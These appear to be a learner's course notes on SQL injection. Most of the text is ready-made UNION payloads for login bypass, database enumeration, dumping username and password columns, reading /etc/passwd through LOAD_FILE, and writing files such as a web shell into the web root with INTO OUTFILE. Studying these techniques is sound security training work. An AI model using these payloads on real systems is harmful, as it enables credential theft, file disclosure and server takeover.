Adding ' single quote ends user-input field after that we can write our SQL code or query.

If we type 
1'; SHOW DATABASES;'
It will be 
```
'%1'; SHOW DATABASES;'
```

#### Subverting Query Logic

![[Pasted image 20261124111328.png]]

```
admin' or '1'='1
```

#### Using Comments
-- and #
#### Union Clause
through a `UNION` injection, we will be able to `SELECT` and dump data from all across the DBMS, from multiple tables and databases.
```
SELECT * from employees UNION SELECT dept_no, dept_name, 3, 4, 5, 6 from departments;

```

#### UNION Injection
' inset this into field to check whether it is vulnerable to sql injection.

Detecting no of columns
ORDER BY:
For example, we can start with `order by 1`, sort by the first column, and succeed, as the table must have at least one column. Then we will do `order by 2` and then `order by 3` until we reach a number that returns an error, or the page does not show any output, which means that this column number does not exist. The final successful column we successfully sorted by gives us the total number of columns.
If we failed at `order by 4`, this means the table has three columns
```
' order by 1-- (Space)
```

UNION:-
 this method always gives an error until we get a success. We can start by injecting a 3 column `UNION` query:
 
```
cn' UNION select 1,2,3-- (Space)
```


### Database Enumeration

Finding what kind of DBMS we are dealing with
![[Pasted image 20261125020635.png]]

#### INFORMATION_SCHEMA
We need following info List of databases, List of tables, List of cols.
INFORMATION_SCHEMA contains all info of databases.

->SCHEMATA
```
SELECT SCHEMA_NAME FROM INFORMATION_SCHEMA.SCHEMATA;
```
It will give us all the databases present. The first three databases are default so ignore them.
```
cn' UNION select 1,schema_name,3,4 from INFORMATION_SCHEMA.SCHEMATA-- -
```

To see what database is currently running
```
cn' UNION select 1,database(),2,3-- -
```

->TABLES
Before we dump data from databases tables we need to know cols and all to make sure UNION worksright

```
cn' UNION select 1,TABLE_NAME,TABLE_SCHEMA,4 from INFORMATION_SCHEMA.TABLES where table_schema='dev'-- -
```

->COLS
```
cn' UNION select 1,COLUMN_NAME,TABLE_NAME,TABLE_SCHEMA from INFORMATION_SCHEMA.COLUMNS where table_name='credentials'-- -
```

->DATA
```
cn' UNION select 1, username, password, 4 from dev.credentials-- -
```


```
cn' UNION select 1, id, username, password from ilfreight
.users-- 
```


## Reading Files
To use this exploitation we need to know what user are we.
```
cn' UNION SELECT 1, user, 3, 4 from mysql.user-- -
```
Once we know our user we can search for priv
Testing if we have super admin permissions.
```
SELECT super_priv FROM mysql.user
```
```
cn' UNION SELECT 1, super_priv, 3, 4 FROM mysql.user-- -
```
If many users so 
```
cn' UNION SELECT 1, super_priv, 3, 4 FROM mysql.user WHERE user="root"-- -
```

To see more
```
cn' UNION SELECT 1, grantee, privilege_type, 4 FROM information_schema.user_privileges WHERE grantee="'root'@'localhost'"-- -
```

If we have FILE access means we can read files might aswell as WRITE FILES.
```
cn' UNION SELECT 1, LOAD_FILE("/etc/passwd"), 3, 4-- -
```

### Writing File
1. User with `FILE` privilege enabled
2. MySQL global `secure_file_priv` variable not enabled
3. Write access to the location we want to write to on the back-end server

```
cn' UNION SELECT 1, variable_name, variable_value, 4 FROM information_schema.global_variables where variable_name="secure_file_priv"-- -
```
`secure_file_priv` value is empty, meaning that we can read/write files to any location.
```
To write a web shell, we must know the base web directory for the web server (i.e. web root). One way to find it is to use `load_file` to read the server configuration, like Apache's configuration found at `/etc/apache2/apache2.conf`, Nginx's configuration at `/etc/nginx/nginx.conf`, or IIS configuration at `%WinDir%\System32\Inetsrv\Config\ApplicationHost.config`, or we can search online for other possible configuration locations. Furthermore, we may run a fuzzing scan and try to write files to different possible web roots, using [this wordlist for Linux](https://github.com/danielmiessler/SecLists/blob/master/Discovery/Web-Content/default-web-root-directory-linux.txt) or [this wordlist for Windows](https://github.com/danielmiessler/SecLists/blob/master/Discovery/Web-Content/default-web-root-directory-windows.txt). Finally, if none of the above works, we can use server errors displayed to us and try to find the web directory that way.
```


```
cn' union select 1,'file written successfully!',3,4 into outfile '/var/www/html/proof.txt'-- -
```

```
cn' union select "",'php shell', "", "" into outfile '/var/www/html/shell.php'-- -
```

